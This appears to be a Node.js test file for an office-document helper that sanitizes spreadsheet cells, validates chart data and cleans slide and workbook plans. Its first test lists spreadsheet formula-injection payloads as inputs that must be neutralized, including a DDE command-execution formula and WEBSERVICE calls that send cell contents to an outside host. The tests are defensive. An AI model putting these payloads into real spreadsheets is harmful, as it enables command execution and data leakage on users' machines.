/* node --test desktop/test */
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const { plan, cell, chart, appFor } = require("../desk-office");

test("cells: numbers stay numbers, sums work, anything that reaches outside becomes text", () => {
  assert.equal(cell("42.5"), 42.5);
  assert.equal(cell("007"), "007");
  for (const ok of ["=SUM(B2:B9)", '=IF(A1>3,"yes (really)","no")', "=B2*1.18", "=Sales!B2+1"]) assert.equal(cell(ok, { sheet: true }), ok);
  for (const bad of ['=WEBSERVICE("http://x/"&A1)', "=cmd|' /c calc'!A0", '=HYPERLINK("http://x",1)', "='[other.xlsx]S'!A1", "@SUM(1)", "+1+cmd", '=IMAGE ("http://x")', "=IF(1,WEBSERVICE (A1))", "=_xlfn.WEBSERVICE(A1)"]) {
    assert.equal(cell(bad, { sheet: true }), `'${bad}`, bad);
  }
});

test("charts need a number for every label", () => {
  const c = chart({ kind: "line", labels: ["Jan", "=1+1"], series: [{ name: "A", values: [1, "2"] }, { values: [3, 4] }] });
  assert.deepEqual(c.rows.map((r) => r.cells), [["", "A", "Series 2"], ["'Jan", 1, 3], ["'=1+1", 2, 4]]);
  assert.equal(chart({ kind: "3d-rocket", labels: ["a"], values: [1] }).kind, "column");
  assert.throws(() => chart({ labels: ["a", "b"], values: [1] }), /one value/);
  assert.throws(() => chart({ labels: ["a"], values: [null] }), /numbers/);
});

test("plans are cleaned, and pictures go through the file rules", () => {
  const p = plan("slides", { accent: "#b9a5ff", slides: [{ title: "Hi", image: "x.png" }] }, (f) => `C:\\ok\\${f}`);
  assert.equal(p.accent, "B9A5FF");
  assert.equal(p.slides[0].image, "C:\\ok\\x.png");
  assert.throws(() => plan("slides", { slides: [{ image: "keys.env" }] }, () => { throw new Error("never opens"); }), /never opens/);
  assert.throws(() => plan("slides", { slides: [] }), /at least one/);
  assert.throws(() => plan("slides", { slides: [{ bullets: Array(9).fill("x") }] }), /8 bullets/);
  assert.equal(plan("workbook", { sheets: [{ name: "a/b:c", rows: [["x"]] }] }).sheets[0].name, "a b c");
  assert.throws(() => plan("workbook", { sheets: [{ name: "A", rows: [[1]] }, { name: "a", rows: [[1]] }] }), /Two sheets/);
  assert.equal(appFor("C:\\a\\b.PPTX"), "PowerPoint");
  assert.equal(appFor("a.txt"), undefined);
});
